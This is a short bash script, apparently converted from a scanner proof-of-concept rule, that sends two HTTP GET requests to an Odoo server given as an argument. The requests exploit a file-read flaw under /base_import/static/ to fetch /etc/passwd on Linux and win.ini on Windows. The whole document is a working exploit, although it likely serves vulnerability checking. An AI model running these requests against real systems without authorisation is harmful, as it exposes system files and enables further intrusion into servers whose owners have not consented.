#!/bin/bash
# Converted from pocs\odoo-file-read.yml


echo "Using ./bin/httpie.exe to run rule linux0..."
./bin/httpie.exe GET "$1/base_import/static/etc/passwd"

echo "Using ./bin/httpie.exe to run rule win0..."
./bin/httpie.exe GET "$1/base_import/static/c:/windows/win.ini"
